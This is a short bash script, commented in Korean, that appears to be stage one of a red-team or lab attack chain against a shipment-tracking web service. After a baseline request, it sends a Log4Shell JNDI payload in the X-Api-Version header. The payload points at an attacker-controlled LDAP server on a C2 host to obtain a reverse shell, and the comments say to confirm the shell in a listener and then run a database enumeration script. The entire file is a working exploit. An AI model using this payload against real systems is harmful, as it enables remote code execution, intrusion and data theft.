#!/bin/bash
# ============================================================
# 1단계 — JNDI 페이로드 전송 (A1-01 ~ A1-02)
# ============================================================
# 전제: 01-ssh-tunnel-and-servers.sh 실행 완료 (리스너 대기 중)
# ============================================================

set -euo pipefail
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../common/targets.env"

C2="$C2_EC2_PRIVATE"
LDAP_PORT="$KALI_LDAP_PORT"
JNDI_STRING="\${jndi:ldap://${C2}:${LDAP_PORT}/ReverseShell}"

echo "=============================================="
echo " 1단계: JNDI 페이로드 전송"
echo " 대상: https://${ALB_DOMAIN}"
echo " JNDI: $JNDI_STRING"
echo "=============================================="

# A1-01: 정상 요청 (기준선)
echo ""
echo "[A1-01] 정상 배송 조회 (기준선)..."
curl -sk -o /dev/null -w "  HTTP %{http_code}  %{time_total}s\n" \
  "https://${ALB_DOMAIN}/api/shipments?trackingNo=SL-202612-000001"

# A1-02: JNDI 페이로드 — X-Api-Version 헤더
echo ""
echo "[A1-02] JNDI 페이로드 전송 (X-Api-Version 헤더)..."
echo "  페이로드: $JNDI_STRING"
read -p "  전송하시겠습니까? (y/n) " -n 1 -r
echo ""
if [[ $REPLY =~ ^[Yy]$ ]]; then
  curl -sk -o /dev/null -w "  HTTP %{http_code}  %{time_total}s\n" \
    -H "X-Api-Version: ${JNDI_STRING}" \
    "https://${ALB_DOMAIN}/api/shipments?trackingNo=SL-202612-000001"
  echo ""
  echo "  → tmux:listener 에서 셸 연결 확인"
  echo "  → 연결 확인 후 03-db-enum-webapp-user.sql 실행"
fi
